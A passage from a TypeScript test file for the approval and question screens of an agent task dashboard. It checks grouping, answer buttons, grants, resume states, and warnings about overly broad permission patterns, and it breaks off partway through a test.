import { issueLinkTarget } from "./issueLink.ts";
import { describe, expect, test } from "bun:test";
import type { Ask, AskBatch } from "@switchboard/protocol";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { AnswerArea } from "./components/Approvals.tsx";
import { t } from "./i18n.ts";
import { task } from "./i18n/task.ts";
import { alwaysShown, fixWaitLine, fixWaitRows, readsTaskAsks, asksReadKey, asksReadOnView, deferredLine, deferredRowLine, deferredRows, confirmable, isWaitAsk, waitingAskRows, waitRowTarget, waitCardPage, askTaskId, notResumed, waitsToResume, isReplyAsk, needsCount, needsItems, needsTotal, settledCount, repliesToTask, takesReply, unlistedApprovals } from "./asks.ts";
import { asksInScope } from "./scope.ts";
import { TIER_LABEL, TIER_NOTE, tierOfRow, tierSections } from "./askTier.ts";
import { asksApi } from "./api/asks.ts";
import { replyAsks } from "../../../packages/core/src/asks-reply.ts";
import { answerButtons, answerRoute, choiceParts, askCardParts, batchLines, BATCH_LABEL, questionHead, replyPreview, replyTarget, hiddenByBatches, grantOf, taskAsks, nowAsks, withoutGrant, appliedLine, askFacts, initialPolicyForm, policyInput, policySummary, broadTarget, previousLines, scopeLabel, blockerLines, groupAsks, keptAnswers, KIND_LABEL, answeredHere, answeredInRow, askRows, rowKey, pruneAnswered, resumeLabel, UNKNOWN_WORKSPACE, issueOpenLink, unblockLinks, unblocksLine, waitersLine, waitingLine, workspaceChips, workspaceKey, workspaceSections, waitChoices, waitGroups, WAIT_KIND_LABEL, cardState, type Answered } from "./asks.ts";

const ask = (over: Partial<Ask>): Ask => ({
  id: "a", kind: "decision", needs: "person", state: "open", at: 1, changedAt: 1, workspace: null, pbi: null, issue: null, task: null, reason: null, question: null, choices: [], questions: [], grants: [], grantHeads: [], grant: null, recommendation: null, next: null,
  source: { label: "記録", url: null, taskId: null }, route: "none", conditions: [], answers: [], place: null, blockers: [], resume: null, subject: null, policy: { scopes: [], note: null, defaults: null, applied: null, previous: null }, unblocks: [], waiting: [], priority: null, ...over,
});

test("groupAsks: the six kinds open, and answered / resolved ones, fall into the three groups in order (answered and resolved share 済んだもの); an empty group is left out", () => {
  const asks = [
    ask({ id: "approval", kind: "approval" }),
    ask({ id: "decision", kind: "decision" }),
    ask({ id: "check", kind: "check" }),
    ask({ id: "confirmation", kind: "confirmation" }),
    ask({ id: "stop", kind: "stop", needs: "auto" }),
    ask({ id: "wait", kind: "wait", needs: "auto" }),
    ask({ id: "answered", kind: "approval", state: "answered" }),
    ask({ id: "resolved-auto", kind: "stop", needs: "auto", state: "resolved" }),
  ];
  const groups = groupAsks(asks);
  expect(groups.map((g) => [g.key, g.label, g.asks.map((a) => a.id)])).toEqual([
    ["person", "あなたの判断待ち", ["approval", "decision", "check", "confirmation"]],
    ["waiting", "待機中", ["wait"]],
    ["auto", "実行中", ["stop"]],
    ["done", "済んだもの", ["answered", "resolved-auto"]],
  ]);
  expect(groupAsks([ask({})]).map((g) => g.key)).toEqual(["person"]);
  expect(Object.keys(KIND_LABEL).sort()).toEqual(["approval", "check", "confirmation", "decision", "notice", "stop", "wait"]);
});

test("groupAsks: a wait on a PR / Issue or a depends stop is 待機中, a usage limit's or a retry's stop 実行中; waitingAskRows leaves out a waiting Task's own wait", () => {
  const pbiWait = ask({ id: "pbi-wait", kind: "wait", needs: "auto", reason: "PR #779 の完了待ち" });
  const depends = ask({ id: "depends", kind: "stop", needs: "auto", reason: "depends: job#5 を頼んだ", source: { label: "停止記録", url: null, taskId: "t1" } });
  const limit = ask({ id: "limit", kind: "stop", needs: "auto", reason: "usage-limit: 5 時間の枠" });
  const retry = ask({ id: "retry", kind: "stop", needs: "auto", reason: "transient: 502" });
  expect(groupAsks([pbiWait, depends, limit, retry]).map((g) => [g.key, g.asks.map((a) => a.id)])).toEqual([["waiting", ["pbi-wait", "depends"]], ["auto", ["limit", "retry"]]]);
  expect(isWaitAsk(pbiWait) && isWaitAsk(depends) && !isWaitAsk(limit) && !isWaitAsk(retry)).toBe(true);
  const ids = (rows: ReturnType<typeof waitingAskRows>) => rows.flatMap((r) => r.asks.map((a) => a.id)).sort();
  expect(ids(waitingAskRows([pbiWait, depends, limit, retry], new Set()))).toEqual(["depends", "pbi-wait"]);
  // the Task t1 is listed by itself: its own stop is that Task's row, not a row again
  expect(ids(waitingAskRows([pbiWait, depends, limit, retry], new Set(["t1"])))).toEqual(["pbi-wait"]);
});

test("waitingAskRows: a PBI's wait row that names its last stage Task is left out while that Task is listed, and stays when it is not", () => {
  const pbiWait = ask({ id: "pbi-wait", kind: "wait", needs: "auto", reason: "PR #779 の完了待ち", source: { label: "#6 の /pbi-complete の release", url: null, taskId: "t_last" } });
  const ids = (rows: ReturnType<typeof waitingAskRows>) => rows.flatMap((r) => r.asks.map((x) => x.id));
  expect(ids(waitingAskRows([pbiWait], new Set(["t_last"])))).toEqual([]);
  expect(ids(waitingAskRows([pbiWait], new Set()))).toEqual(["pbi-wait"]);
});

test("waitRowTarget: a PBI's wait row with its last stage Task opens that Task, one without a Task is the PBI's page in the app, one with neither is null", () => {
  const pbi = { number: 6, title: "待つ", url: "https://github.com/o/r/issues/6" };
  const row = (asks: Ask[]) => askRows(asks)[0]!;
  const wait = (id: string, taskId: string | null) => ask({ id, kind: "wait", needs: "auto", pbi, workspace: { id: "ws_a", name: "a" }, source: { label: "#6 の /pbi-complete の release", url: null, taskId } });
  expect(waitRowTarget(row([wait("w1", "t_last")]))).toEqual({ taskId: "t_last" });
  const noTask = waitRowTarget(row([wait("w2", null)]));
  expect(noTask).toEqual({ issue: { workspaceId: "ws_a", number: 6, url: pbi.url } });
  expect("href" in noTask!).toBe(false);
  expect(waitRowTarget(row([ask({ id: "n", kind: "wait", needs: "auto" })]))).toBeNull();
  // the second question alone has the Task: the row still opens it
  expect(waitRowTarget(row([wait("w3", null), wait("w4", "t_second")]))).toEqual({ taskId: "t_second" });
  expect(askTaskId(ask({ task: { id: "t_own", title: "x", stageIssue: null } }))).toBe("t_own");
  // a notice of the PBI is not a way to its page; a confirmation put off with no Task is
  expect(waitRowTarget(row([ask({ id: "notice", kind: "notice", needs: "auto", pbi, workspace: { id: "ws_a", name: "a" } })]))).toBeNull();
  const later = waitingAskRows([ask({ id: "later", kind: "confirmation", state: "held", deferred: "later", pbi, workspace: { id: "ws_a", name: "a" } })], new Set())[0]!;
  expect(waitRowTarget(later)).toEqual({ issue: { workspaceId: "ws_a", number: 6, url: pbi.url } });
});

test("waitCardPage: a 判断待ち card of a wait with no Task opens the PBI's page; one with its Task, and a question that is not a wait, keep the title's link", () => {
  const pbi = { number: 6, title: "待つ", url: "https://github.com/o/r/issues/6" };
  const of = (kind: Ask["kind"], taskId: string | null) => ask({ id: "c", kind, needs: "auto", pbi, workspace: { id: "ws_a", name: "a" }, source: { label: "#6 の /pbi-complete の release", url: null, taskId } });
  expect(waitCardPage(of("wait", null))).toEqual({ workspaceId: "ws_a", number: 6, url: pbi.url });
  expect(waitCardPage(of("wait", "t_last"))).toBeNull();
  expect(waitCardPage(of("notice", null))).toBeNull();
});

test("unblocksLine: none waiting is null; two say 答えると 2 件が進められる", () => {
  const pbi = (n: number) => ({ number: n, title: `t${n}`, url: `https://github.com/o/r/issues/${n}` });
  expect(unblocksLine(ask({}))).toBeNull();
  expect(unblocksLine(ask({ unblocks: [pbi(20), pbi(21)] }))).toBe("答えると 2 件が進められる");
});

test("waitingLine: a question whose answer does not close its PBI says how many wait for the PBI, never 答えると; one that closes it says 答えると only; both in two languages", () => {
  const pbi = (n: number) => ({ number: n, title: `t${n}`, url: `https://github.com/o/r/issues/${n}` });
  const waits = ask({ waiting: [pbi(20), pbi(21)] });
  const closes = ask({ unblocks: [pbi(20)], waiting: [pbi(30)] });
  expect(waitingLine(ask({}))).toBeNull();
  expect(waitersLine(ask({}))).toBeNull();
  expect(waitingLine(waits)).toBe("この PBI が済むのを待っている 2 件");
  expect(unblocksLine(waits)).toBeNull();
  expect(waitersLine(waits)).toBe("この PBI が済むのを待っている 2 件");
  // one badge: what an answer lets go on wins
  expect(waitingLine(closes)).toBeNull();
  expect(waitersLine(closes)).toBe("答えると 1 件が進められる");
  // the same two in English (the language is fixed when the page loads, so the entries are read directly)
  expect(t(task.waitingForPbi, { count: 2 }, "en")).toBe("2 waiting for this PBI to be done");
  expect(t(task.unblocks, { count: 1 }, "en")).toBe("Answering lets 1 more go on");
});

test("groupAsks keeps the order the API gave within a group (the person's are ranked by the API, not here)", () => {
  const asks = [ask({ id: "few", at: 3 }), ask({ id: "auto", needs: "auto" }), ask({ id: "many", at: 1, unblocks: [{ number: 2, title: "t", url: "u" }] }), ask({ id: "held", state: "held", at: 2 })];
  expect(groupAsks(asks)[0]!.asks.map((a) => a.id)).toEqual(["few", "many", "held"]);
});

test("workspaceSections: one heading per Workspace, the most questions first, then by name, the unknown (null) last; each keeps the order given", () => {
  const a = { id: "wa", name: "alpha" };
  const b = { id: "wb", name: "beta" };
  const c = { id: "wc", name: "gamma" };
  const asks = [
    ask({ id: "n1" }),
    ask({ id: "c1", workspace: c }),
    ask({ id: "b1", workspace: b }),
    ask({ id: "n2" }),
    ask({ id: "n3" }),
    ask({ id: "a1", workspace: a }),
    ask({ id: "c2", workspace: c }),
    ask({ id: "b2", workspace: b }),
    ask({ id: "a2", workspace: a }),
    ask({ id: "c3", workspace: c }),
  ];
  expect(workspaceSections(asks).map((s) => [s.key, s.name, s.asks.map((x) => x.id)])).toEqual([
    ["wc", "gamma", ["c1", "c2", "c3"]],
    ["wa", "alpha", ["a1", "a2"]],
    ["wb", "beta", ["b1", "b2"]],
    // the unknown one comes last though it has as many as the most
    ["", UNKNOWN_WORKSPACE, ["n1", "n2", "n3"]],
  ]);
  expect(UNKNOWN_WORKSPACE).toBe("Workspace 不明");
  expect(workspaceSections([])).toEqual([]);
});

test("workspaceChips: every Workspace in the headings' order, counting only the person's to answer (open for the person, or held); one with only answered questions shows 0", () => {
  const a = { id: "wa", name: "alpha" };
  const b = { id: "wb", name: "beta" };
  const asks = [
    ask({ id: "a-open", workspace: a }),
    ask({ id: "a-held", workspace: a, state: "held" }),
    ask({ id: "a-auto", workspace: a, kind: "wait", needs: "auto" }),
    ask({ id: "b-answered", workspace: b, state: "answered" }),
    ask({ id: "b-resolved", workspace: b, state: "resolved" }),
    ask({ id: "b-answered2", workspace: b, state: "answered" }),
    ask({ id: "n-open" }),
  ];
  expect(workspaceChips(asks)).toEqual([
    { key: "wa", name: "alpha", count: 2 },
    { key: "wb", name: "beta", count: 0 },
    { key: "", name: UNKNOWN_WORKSPACE, count: 1 },
  ]);
});

test("the 判断待ち screen under a scope: only the scope Workspace's questions, none for a Workspace without any, and its own count", () => {
  const asks = [ask({ id: "a1", workspace: { id: "wa", name: "alpha" } }), ask({ id: "b1", workspace: { id: "wb", name: "beta" } }), ask({ id: "b2", workspace: { id: "wb", name: "beta" } })];
  const chips = workspaceChips(asks);
  expect(asksInScope(asks, "wb").map((a) => a.id)).toEqual(["b1", "b2"]);
  expect(chips.find((c) => c.key === "wb")?.count).toBe(2);
  // a registered Workspace with no question: nothing, not every other Workspace's
  expect(asksInScope(asks, "wc")).toEqual([]);
  expect(asksInScope(asks, null).length).toBe(3);
});

test("askFacts: every fact is there, a null one says 不明; the recommendation is <choice> — <why>; links go to the record", () => {
  const empty = askFacts(ask({}));
  expect(empty.map((f) => f.label)).toEqual(["対象リポジトリ", "PBI", "Task", "停止理由", "問い", "推奨と根拠", "回答後", "元の記録"]);
  expect(empty.filter((f) => f.label !== "元の記録").every((f) => f.value === "不明")).toBe(true);
  const full = askFacts(
    ask({
      workspace: { id: "ws", name: "switchboard" }, pbi: { number: 3, title: "PBI: 判断待ち", url: "https://github.com/o/r/issues/3" }, task: { id: "tk", title: "#3 実装" }, reason: "実装の判断", question: "どちらにするか",
      choices: ["A: 置き換える", "B: 新しい画面"], recommendation: { choice: "A", why: "画面を増やさない" }, next: "#3 の続きの工程 Task", source: { label: "#9 の ## 判断待ち", url: "https://github.com/o/r/issues/9", taskId: null },
    }),
  );
  const by = Object.fromEntries(full.map((f) => [f.label, f]));
  expect(by["対象リポジトリ"]!.value).toBe("switchboard");
  expect(by["PBI"]).toEqual({ label: "PBI", value: "#3 PBI: 判断待ち", link: { workspaceId: "ws", number: 3, url: "https://github.com/o/r/issues/3" } });
  expect(by["Task"]!.value).toBe("#3 実装");
  expect(by["選択肢"]!.value).toBe("A: 置き換える\nB: 新しい画面");
  expect(by["推奨と根拠"]!.value).toBe("A — 画面を増やさない");
  expect(by["元の記録"]).toEqual({ label: "元の記録", value: "#9 の ## 判断待ち", link: { workspaceId: "ws", url: "https://github.com/o/r/issues/9" } });
  expect(askFacts(ask({ recommendation: { choice: "A", why: "" } })).find((f) => f.label === "推奨と根拠")!.value).toBe("A");
  // a question tool's check: its options carry ` (Recommended)`, so no 推奨と根拠 that would say 不明
  const q = { header: null, question: "PR #1 をマージしてよいか", options: [{ label: "マージする (Recommended)", description: null }], multiSelect: false };
  expect(askFacts(ask({ kind: "check", questions: [q] })).map((f) => f.label)).not.toContain("推奨と根拠");
  // a task with no title is named by its id
  expect(askFacts(ask({ task: { id: "tk_1", title: null } })).find((f) => f.label === "Task")!.value).toBe("tk_1");
});

test("askFacts: the recommendation is not said again where the card says its reason under the recommended button", () => {
  const given = { choices: ["A: 置き換える", "B: 足す"], recommendation: { choice: "A", why: "小さい" }, answers: ["choice"] as Ask["answers"] };
  expect(askFacts(ask(given)).map((f) => f.label)).not.toContain("推奨と根拠");
  expect(askCardParts(ask(given)).unknown).not.toContain("推奨と根拠");
  // no button takes it (answered), or the reason is empty: the fact stays
  expect(askFacts(ask({ ...given, answers: [] })).map((f) => f.label)).toContain("推奨と根拠");
  expect(askFacts(ask({ ...given, recommendation: { choice: "A", why: "" } })).map((f) => f.label)).toContain("推奨と根拠");
});

test("askFacts: an automatic one lists its conditions as key: value, met ones marked", () => {
  const facts = askFacts(ask({ needs: "auto", kind: "wait", conditions: [{ key: "pr#70", value: "open", met: false }, { key: "issue#71", value: "closed", met: true }] }));
  expect(facts.find((f) => f.label === "条件")!.value).toBe("pr#70: open\nissue#71: closed（済み）");
  expect(askFacts(ask({})).some((f) => f.label === "条件")).toBe(false);
});

test("answerButtons: an approval's two; a decision's recommended choice first with （推奨）, the other, and 保留; a check without choices has none; no answers, no buttons", () => {
  const approval = answerButtons(ask({ kind: "approval", answers: ["allow", "deny"], reason: "ツールの実行に承認が要る: Write", task: { id: "tk", title: "書く Task" }, next: "Task「書く Task」がそのまま続く" }));
  expect(approval.map((b) => [b.label, b.answer, b.send, b.target, b.primary])).toEqual([
    ["承認して続行", { kind: "allow" }, "Write を許可", "Task「書く Task」", true],
    ["拒否", { kind: "deny" }, "拒否", "Task「書く Task」", false],
  ]);
  const decision = answerButtons(
    ask({ kind: "decision", answers: ["choice", "text", "hold"], choices: ["A: DB — 影響: 表が増える", "B: ファイル — 影響: 移行が要らない"], recommendation: { choice: "B", why: "小さい" }, issue: { number: 9, url: "u" }, next: "#3 の続きの工程 Task" }),
  );
  expect(decision.map((b) => [b.label, b.primary])).toEqual([["B: ファイル（推奨）", true], ["A: DB", false], ["保留", false]]);
  expect(decision[0]).toMatchObject({ answer: { kind: "choice", choice: "B: ファイル — 影響: 移行が要らない" }, send: "B: ファイル — 影響: 移行が要らない", target: "Issue #9", next: "#3 の続きの工程 Task" });
  expect(decision[2]).toMatchObject({ answer: { kind: "hold" }, next: "続行しない", sub: "続行しない" });
  expect(decision.map((b) => b.sub)).toEqual(["影響: 移行が要らない", "影響: 表が増える", "続行しない"]);
  // free text only: the card's text box
  expect(answerButtons(ask({ kind: "check", answers: ["text"], task: { id: "tk", title: "t" } }))).toEqual([]);
  expect(answerButtons(ask({ kind: "confirmation", answers: ["confirm"], question: "スマホで読める" })).map((b) => [b.label, b.answer])).toEqual([["確認した", { kind: "confirm", ok: true }]]);
  expect(answerButtons(ask({ kind: "stop", answers: [], blockers: [{ kind: "runner", detail: "x" }] }))).toEqual([]);
  // a full-width colon needs no space; a time is not a choice's head
  expect(answerButtons(ask({ kind: "check", answers: ["choice"], choices: ["A：置き換える"], recommendation: { choice: "A", why: "" } }))[0]!.label).toBe("A：置き換える（推奨）");
  expect(answerButtons(ask({ kind: "check", answers: ["choice"], choices: ["10:00 に再実行する", "A: 今すぐ"], recommendation: { choice: "A", why: "" } })).map((b) => b.label)).toEqual(["A: 今すぐ（推奨）", "10:00 に再実行する"]);
});

test("choiceParts: the head, the impact and the grant of a choice, apart", () => {
  expect(choiceParts("B: ファイル — 影響: 移行が要らない")).toEqual({ head: "B: ファイル", impact: "影響: 移行が要らない", grant: null });
  expect(choiceParts("B: 登録する — 影響: 毎日 PR が出る — 許可: 定期実行 sch_x を登録することだけ許可します")).toEqual({ head: "B: 登録する", impact: "影響: 毎日 PR が出る", grant: "定期実行 sch_x を登録することだけ許可します" });
  expect(choiceParts("A: 登録しない — 許可: 何もしない")).toEqual({ head: "A: 登録しない", impact: null, grant: "何もしない" });
  expect(choiceParts("10:00 に再実行する")).toEqual({ head: "10:00 に再実行する", impact: null, grant: null });
  expect(choiceParts("B: ファイル — 影響：移行が要らない")).toEqual({ head: "B: ファイル", impact: "影響：移行が要らない", grant: null });
});

test("answerRoute: one line per question — an Issue's answer is written there, a Task's is sent to it; no next reads as unknown", () => {
  expect(answerRoute(ask({ kind: "decision", issue: { number: 9, url: "u" }, next: "#3 の続きの工程 Task" }))).toBe("答えは Issue #9 に書かれます。続き: #3 の続きの工程 Task");
  expect(answerRoute(ask({ kind: "check", task: { id: "tk", title: "書く Task" }, next: "Task が続く" }))).toBe("答えは Task「書く Task」に送られます。続き: Task が続く");
  expect(answerRoute(ask({ kind: "check", task: { id: "tk", title: "t" }, next: null }))).toContain("続き: 不明");
  // a stage Task's stop that takes a grant: the grant is sent to the stopped Task, as its button sends it
  const stop = ask({ kind: "stop", issue: { number: 42, url: "u" }, task: { id: "tk", title: "工程" }, answers: ["grant"], grant: "PR #1 をマージすることだけ許可します", next: "Task が続く" });
  expect(answerRoute(stop)).toBe("答えは Task「工程」に送られます。続き: Task が続く");
  expect(answerButtons(stop)[0]!.target).toBe("Task「工程」");
});

test("resumeLabel: answered, waiting to resume with its reason, running, failed with its reason; nothing before an answer", () => {
  expect(resumeLabel(ask({ state: "open" }))).toBeNull();
  expect(resumeLabel(ask({ state: "answered" }))).toEqual({ text: "回答済み", tone: "ok" });
  expect(resumeLabel(ask({ state: "answered", resume: { state: "queued", reason: "PR #70 が未マージ", taskId: null, at: 1 } }))).toEqual({ text: "再開待ち: PR #70 が未マージ", tone: "wait" });
  expect(resumeLabel(ask({ state: "answered", resume: { state: "running", reason: null, taskId: "tk", at: 1 } }))).toEqual({ text: "実行中", tone: "ok" });
  expect(resumeLabel(ask({ state: "open", resume: { state: "failed", reason: "budget exceeded", taskId: "tk", at: 1 } }))).toEqual({ text: "再開失敗: budget exceeded", tone: "bad" });
});

test("blockerLines: what an answer does not take away, one line each", () => {
  expect(
    blockerLines(ask({ blockers: [{ kind: "depends", detail: "PR #70 が未マージ" }, { kind: "condition", detail: "ci: failure" }, { kind: "runner", detail: "git push origin: denied（ランナー側の拒否。回答では解除されません）" }] })),
  ).toEqual(["回答だけでは解除されません: PR #70 が未マージ", "回答だけでは解除されません: ci: failure", "git push origin: denied（ランナー側の拒否。回答では解除されません）"]);
});

test("pruneAnswered / keptAnswers: the list replaces an answer it has the question of; one that left it stays as its card; a 409's notice stays until its question changes", () => {
  const check = ask({ id: "check:t1:9", kind: "check", state: "answered", task: { id: "t1", title: "t" } });
  const approval = ask({ id: "approval:t2:p", kind: "approval", state: "answered", task: { id: "t2", title: "t" } });
  const decision = ask({ id: "decision:ws#3@a", kind: "decision", state: "answered", workspace: { id: "ws", name: "w" }, pbi: { number: 3, title: "p", url: "u" } });
  const changed = ask({ id: "check:t3:4", kind: "check", changedAt: 5 });
  const m = new Map<string, Answered>([[check.id, { ask: check }], [approval.id, { ask: approval }], [decision.id, { ask: decision }], [changed.id, { ask: changed, changes: ["PR #12 の差分が変わりました"], changed: true }]]);
  // the list: the approval answered (same id), `#3` answered under its new id, the check gone, the changed one as it was
  const list = [ask({ id: approval.id, kind: "approval", state: "resolved" }), ask({ id: "decision:ws#3@b", kind: "decision", state: "answered", workspace: { id: "ws", name: "w" }, pbi: { number: 3, title: "p", url: "u" } }), ask({ id: changed.id, kind: "check", changedAt: 5 })];
  const pruned = pruneAnswered(m, list);
  expect([...pruned.keys()].sort()).toEqual([changed.id, check.id].sort());
  expect(keptAnswers(pruned, list).map((a) => a.id)).toEqual([check.id]);
  // the changed question moved again: its notice goes
  expect([...pruneAnswered(pruned, [ask({ id: changed.id, kind: "check", changedAt: 6 })]).keys()]).not.toContain(changed.id);
  // an answer with neither PBI nor Task is not taken for another one answered
  const bare = ask({ id: "x", kind: "stop", state: "answered" });
  expect(keptAnswers(new Map([["x", { ask: bare }]]), [ask({ id: "y", kind: "stop", state: "answered" })]).map((a) => a.id)).toEqual(["x"]);
});

test("answered card gives way to the next question", () => {
  const t1 = { id: "t1", title: "t" };
  const answered = ask({ id: "check:t1:9", kind: "check", state: "answered", task: t1 });
  const m = new Map<string, Answered>([[answered.id, { ask: answered }]]);
  // the Task went on: its answered check left the list, the card stays
  expect(keptAnswers(pruneAnswered(m, []), []).map((a) => a.id)).toEqual([answered.id]);
  // only another Task's question: the card stays
  const other = [ask({ id: "check:t2:3", kind: "check", state: "open", task: { id: "t2", title: "u" } })];
  expect(keptAnswers(pruneAnswered(m, other), other).map((a) => a.id)).toEqual([answered.id]);
  // the same Task stopped again with an open question (a check or a stop): the card gives way
  for (const next of [ask({ id: "check:t1:14", kind: "check", state: "open", task: t1 }), ask({ id: "stop:t1:s", kind: "stop", state: "open", task: t1 })]) {
    const list = [...other, next];
    const pruned = pruneAnswered(m, list);
    expect(keptAnswers(pruned, list)).toEqual([]);
    // the next question answered too and gone from the list: the first card does not come back
    expect(keptAnswers(pruneAnswered(pruned, []), [])).toEqual([]);
  }
});

const subject = { kind: "approval" as const, op: "exec", target: "bun test packages/core", conditions: [], head: null };
const NOW = Date.parse("2026-10-17T12:00:00Z");

test("policy: summary — an exec approval with two conditions and a 30-day expiry gives five lines; no condition says なし", () => {
  const a = ask({ subject });
  const input = { scope: "repo" as const, target: "bun test*", when: [{ key: "area", value: "web" }, { key: "ci", value: "green" }], expiresAt: NOW + 30 * 86_400_000 };
  expect(policySummary(a, input, "bun test を許可", NOW)).toEqual(["操作: exec", "対象: bun test*", "条件: area=web ci=green", "期限: 2026-11-16（あと 30 日）", "回答: bun test を許可"]);
  expect(policySummary(a, { ...input, when: [] }, "許可", NOW)[2]).toBe("条件: なし");
});

test("policySummary warns on a target that matches every subcommand", () => {
  const a = ask({ subject });
  const input = { scope: "repo" as const, target: "bun *", when: [], expiresAt: NOW + 30 * 86_400_000 };
  const warn = (target: string, x = a) => policySummary(x, { ...input, target }, "許可", NOW).filter((l) => l.startsWith("広い指定"));
  expect(policySummary(a, input, "許可", NOW).slice(0, 3)).toEqual(["操作: exec", "対象: bun *", "広い指定: bun のどのサブコマンドにも当たります"]);
  expect(warn("cmd:git *")).toEqual(["広い指定: git のどのサブコマンドにも当たります"]);
  expect(warn("npm{,x} *")).toEqual(["広い指定: npm / npmx のどのサブコマンドにも当たります"]);
  expect(warn("bun test *")).toEqual([]);
  expect(warn("git status")).toEqual([]);
  expect(warn("src/*", ask({ subject: { ...subject, op: "write" } }))).toEqual([]);
  expect(broadTarget("exec", "bun * ?")).toEqual(["bun"]);
  expect([broadTarget("exec", "bun"), broadTarget("exec", "b* test"), broadTarget("write", "src *")]).toEqual([null, null, null]);
});

test("policySummary warns on a program prefix wildcard", () => {
  const a = ask({ subject });
  const input = { scope: "repo" as const, target: "bun*", when: [], expiresAt: NOW + 30 * 86_400_000 };
  const warn = (target: string, x = a) => policySummary(x, { ...input, target }, "許可", NOW).filter((l) => l.startsWith("広い指定"));
  const line = (name: string, stem: string) => `広い指定: ${name} は ${stem} のどのサブコマンドにも、${stem} で始まる別のプログラムにも当たります`;
  expect(warn("cmd:bun*")).toEqual([line("bun*", "bun")]);
  expect(warn("cmd:git*")).toEqual([line("git*", "git")]);
  expect(warn("cmd:npm{,x}*")).toEqual([line("npm* / npmx*", "npm / npmx")]);
  expect(warn("bun* *")).toEqual([line("bun*", "bun")]);
  // a bare `bun*` is a path pattern to core's globMatch (no command matches it); a trailing `?` is one character, not every subcommand
  for (const target of ["bun*", "npm{,x}*", "cmd:bun?", "bun test*", "bun", "b* test", "bun* test", "*"]) expect(warn(target)).toEqual([]);
  expect(warn("src*", ask({ subject: { ...subject, op: "write" } }))).toEqual([]);
});

test("policy: scope labels — the three ranges name the PBI number and the workspace", () => {
  const a = ask({ pbi: { number: 938, title: "t", url: "u" }, workspace: { id: "w", name: "switchboard" } });
  expect(["once", "pbi", "repo"].map((s) => scopeLabel(s as "once", a))).toEqual(["今回のみ", "この PBI 内（#938）", "このリポジトリ（switchboard）"]);
});

test("policy: previous — why and the changes are lined up as the server gave them; null gives none", () => {
  const policy = { scopes: [], note: null, defaults: null, applied: null, previous: { id: "pol_1", answer: { kind: "choice" as const, choice: "A: マージする" }, at: NOW, why: "期限切れ", changes: ["対象: PR #12 → PR #13"] } };
  expect(previousLines(ask({ policy }))).toEqual(["前回の回答: A: マージする（2026-10-17、方針 pol_1）", "適用しなかった理由: 期限切れ", "対象: PR #12 → PR #13"]);
  expect(previousLines(ask({}))).toEqual([]);
});

test("policy: applied — the summary as one line; null gives none; the form starts at 今回のみ and sends nothing until a range is chosen", () => {
  const policy = { scopes: ["once" as const, "repo" as const], note: null, defaults: { target: "PR #12", when: [{ key: "area", value: "web" }], expiresAt: NOW + 86_400_000 }, applied: { id: "pol_1", scope: "repo" as const, at: NOW, summary: "repo / gh pr merge PR #12 / 期限 2026-10-18" }, previous: null };
  expect(appliedLine(ask({ policy }))).toBe("方針で回答: repo / gh pr merge PR #12 / 期限 2026-10-18");
  expect(appliedLine(ask({}))).toBeNull();
  const form = initialPolicyForm(ask({ policy }))!;
  expect(policyInput(form)).toBeUndefined();
  // opened and left at 今回のみ: kept as a one-time policy; a stage Task's PBI is named too
  expect(policyInput({ ...form, opened: true })).toEqual({ scope: "once", target: "PR #12", when: [], expiresAt: null });
  expect(scopeLabel("pbi", ask({ task: { id: "t", title: null, stageIssue: 938 } }))).toBe("この PBI 内（#938）");
  const repo = policyInput({ ...form, opened: true, scope: "repo", when: [{ ...form.when[0]!, on: false }] })!;
  expect(repo).toMatchObject({ scope: "repo", target: "PR #12", when: [] });
  expect(initialPolicyForm(ask({}))).toBeNull();
});

test("policy: the expiry day is the JST date, and it ends at 23:59:59 JST whatever the browser's time zone", () => {
  // 2026-10-18T16:00Z is 01:00 JST on 10/19
  const policy = { scopes: ["once" as const, "repo" as const], note: null, defaults: { target: "PR #12", when: [], expiresAt: Date.parse("2026-10-18T16:00:00Z") }, applied: null, previous: null };
  const form = initialPolicyForm(ask({ policy }))!;
  expect(form.expires).toBe("2026-10-19");
  expect(policyInput({ ...form, opened: true, scope: "repo" })!.expiresAt).toBe(Date.parse("2026-10-19T14:59:59Z"));
});

test("grant button: a stop with a grant gets この操作だけ許可して続ける first, sending the grant — to the Task, a stage Task's too", () => {
  const GRANT = "定期実行 sch_x を POST /api/schedules に登録することだけ許可します";
  const stop = ask({ kind: "stop", answers: ["grant", "text"], grant: GRANT, task: { id: "tk", title: "t" }, next: "Task「t」が続く" });
  const [b] = answerButtons(stop);
  expect(b).toMatchObject({ label: "この操作だけ許可して続ける", answer: { kind: "grant", grant: GRANT }, send: GRANT, grant: GRANT, target: "Task「t」", primary: true });
  expect(answerButtons({ ...stop, issue: { number: 306, url: "u" } })[0]!.target).toBe("Task「t」");
  // a stop without one has no such button
  expect(answerButtons(ask({ kind: "stop", answers: ["text"] }))).toEqual([]);
});

test("choice grant line: a choice's ` — 許可: ` is its grant, sent with the choice and shown on its own line", () => {
  const B = "B: 登録する — 影響: 毎日 PR が出る — 許可: 定期実行 sch_x を登録することだけ許可します";
  expect(grantOf(B)).toBe("定期実行 sch_x を登録することだけ許可します");
  expect(withoutGrant(B)).toBe("B: 登録する — 影響: 毎日 PR が出る");
  expect(grantOf("A: 登録しない")).toBeNull();
  const [rec, a] = answerButtons(ask({ kind: "check", answers: ["choice", "text"], choices: ["A: 登録しない", B], recommendation: { choice: "B", why: "" } }));
  expect(rec).toMatchObject({ label: "B: 登録する（推奨）", sub: "影響: 毎日 PR が出る", send: B, grant: "定期実行 sch_x を登録することだけ許可します" });
  expect(a).toMatchObject({ send: "A: 登録しない", grant: null });
});

test("taskAsks: a Task's screen takes its open checks and the stops a person answers, not another Task's or automatic ones", () => {
  const t = { id: "tk", title: "t" };
  const list = [ask({ id: "c", kind: "check", task: t }), ask({ id: "s", kind: "stop", task: t }), ask({ id: "auto", kind: "stop", needs: "auto", task: t }), ask({ id: "done", kind: "check", state: "answered", task: t }), ask({ id: "other", kind: "check", task: { id: "tk2", title: "u" } }), ask({ id: "ap", kind: "approval", task: t })];
  expect(taskAsks(list, "tk").map((a) => a.id)).toEqual(["c", "s"]);
});

test("nowAsks: the 「いま」 tab takes the Task's open approvals, checks, stops and waits a person answers — more than the conversation — and not another Task's, answered or automatic ones", () => {
  const t = { id: "tk", title: "t" };
  const list = [
    ask({ id: "ap", kind: "approval", task: t }),
    ask({ id: "c", kind: "check", task: t }),
    ask({ id: "s", kind: "stop", task: t }),
    ask({ id: "w", kind: "wait", task: t }),
    ask({ id: "auto", kind: "wait", needs: "auto", task: t }),
    ask({ id: "done", kind: "check", state: "answered", task: t }),
